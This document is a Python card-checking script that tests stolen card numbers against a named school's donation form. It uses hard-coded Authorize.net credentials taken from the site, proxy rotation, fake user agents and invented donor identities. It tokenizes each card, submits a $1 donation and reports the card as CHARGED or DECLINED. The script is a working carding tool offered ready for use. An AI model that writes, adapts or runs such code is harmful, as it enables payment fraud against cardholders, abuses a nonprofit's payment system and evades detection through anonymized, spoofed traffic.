import requests
import json
import re
import time
import random
import sys
import warnings
from faker import Faker

warnings.filterwarnings('ignore')
fake = Faker()

CLIENT_KEY = "88uBHDjfPcY77s4jP6JC5cNjDH94th85m2sZsq83gh4pjBVWTYmc4WUdCW7EbY6F"
API_LOGIN_ID = "93HEsxKeZ4D"
BASE_URL = "https://www.jetsschool.org"
FORM_ID = "6913"
AUTHORIZE_API_URL = "https://api2.authorize.net/xml/v1/request.api"

class AuthorizeNetChecker:
    def __init__(self, proxy=None):
        self.session = requests.Session()
        if proxy:
            if len(proxy.split(':')) == 4:
                p = proxy.split(':')
                proxy_str = f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
            else:
                proxy_str = f"http://{proxy}"
            self.session.proxies = {"http": proxy_str, "https": proxy_str}
            
        self.user_agent = fake.user_agent()
        self.session.headers.update({
            "User-Agent": self.user_agent,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        })

    def get_initial_cookies(self):
        try: self.session.get(f"{BASE_URL}/donate/?form-id={FORM_ID}", timeout=20)
        except: pass

    def tokenize_cc(self, cc, mm, yy, cvv):
        try:
            expire_token = f"{mm}{yy[-2:]}"
            timestamp = str(int(time.time() * 1000))
            
            payload = {
                "securePaymentContainerRequest": {
                    "merchantAuthentication": {
                        "name": API_LOGIN_ID,
                        "clientKey": CLIENT_KEY
                    },
                    "data": {
                        "type": "TOKEN",
                        "id": timestamp,
                        "token": {
                            "cardNumber": cc,
                            "expirationDate": expire_token,
                            "cardCode": cvv
                        }
                    }
                }
            }

            headers = {
                "Content-Type": "application/json",
                "Origin": BASE_URL,
                "Referer": f"{BASE_URL}/",
                "User-Agent": self.user_agent
            }
            
            resp = self.session.post(AUTHORIZE_API_URL, json=payload, headers=headers, timeout=20)
            data = json.loads(resp.content.decode("utf-8-sig"))

            if data.get("messages", {}).get("resultCode") == "Ok":
                descriptor = data["opaqueData"]["dataDescriptor"]
                value = data["opaqueData"]["dataValue"]
                return descriptor, value, None
            else:
                msg = data.get("messages", {}).get("message", [{}])[0].get("text", "Tokenization Failed")
                return None, None, msg
        except Exception as e:
            return None, None, str(e)

    def submit_donation(self, cc_line, descriptor, value):
        first_name = fake.first_name()
        last_name = fake.last_name()
        email = f"{first_name.lower()}.{last_name.lower()}{random.randint(100,999)}@gmail.com"
        
        try:
            page_resp = self.session.get(f"{BASE_URL}/donate/?form-id={FORM_ID}", timeout=20)
            hash_match = re.search(r'name="give-form-hash" value="(.*?)"', page_resp.text)
            form_hash = hash_match.group(1) if hash_match else None
        except:
            return "ERROR", "Failed to load donation page"

        if not form_hash:
            return "ERROR", "Could not find give-form-hash"

        # FULL CORE PAYLOAD AS REQUESTED
        data = {
            "give-form-id": FORM_ID,
            "give-form-title": "Donate",
            "give-current-url": f"{BASE_URL}/donate/?form-id={FORM_ID}",
            "give-form-url": f"{BASE_URL}/donate/",
            "give-form-minimum": "1.00",
            "give-form-maximum": "999999.99",
            "give-amount": "1.00",
            "payment-mode": "authorize",
            "give_first": first_name,
            "give_last": last_name,
            "give_email": email,
            "give_authorize_data_descriptor": descriptor,
            "give_authorize_data_value": value,
            "give_action": "purchase",
            "give-gateway": "authorize",
            "give-form-hash": form_hash,
            "card_address": fake.street_address(),
            "card_city": fake.city(),
            "card_state": fake.state_abbr(),
            "card_zip": fake.zipcode(),
            "billing_country": "US",
            "card_number": "0000000000000000", 
            "card_cvc": "000",
            "card_name": "0000000000000000",
            "card_exp_month": "00",
            "card_exp_year": "00",
            "card_expiry": "00 / 00"
        }

        try:
            resp = self.session.post(f"{BASE_URL}/donate/?payment-mode=authorize&form-id={FORM_ID}", data=data, timeout=30)
            text = resp.text.lower()
            
            if "donation confirmation" in text or "thank you" in text or "payment complete" in text:
                return "CHARGED", "Payment Successful! ❤️"
            
            err_match = re.search(r'class="give_error">(.*?)<', resp.text)
            if err_match:
                return "DECLINED", err_match.group(1)
            
            return "DECLINED", "Transaction Declined"
        except Exception as e:
            return "ERROR", str(e)

if __name__ == "__main__":
    # Command usage API: python checker.py CC|MM|YY|CVV PROXY
    if len(sys.argv) < 2:
        print(json.dumps({"status": "ERROR", "msg": "No CC provided"}))
        sys.exit()

    cc_input = sys.argv[1]
    proxy_input = sys.argv[2] if len(sys.argv) > 2 else None
    
    try:
        cc, mm, yy, cvv = cc_input.split("|")
        bot = AuthorizeNetChecker(proxy_input)
        bot.get_initial_cookies()
        
        desc, val, err = bot.tokenize_cc(cc, mm, yy, cvv)
        if desc:
            status, msg = bot.submit_donation(cc_input, desc, val)
            result = {"status": status, "msg": msg}
        else:
            result = {"status": "ERROR", "msg": f"Token Fail: {err}"}
    except Exception as e:
        result = {"status": "ERROR", "msg": str(e)}

    # Send Output
    print(json.dumps(result))
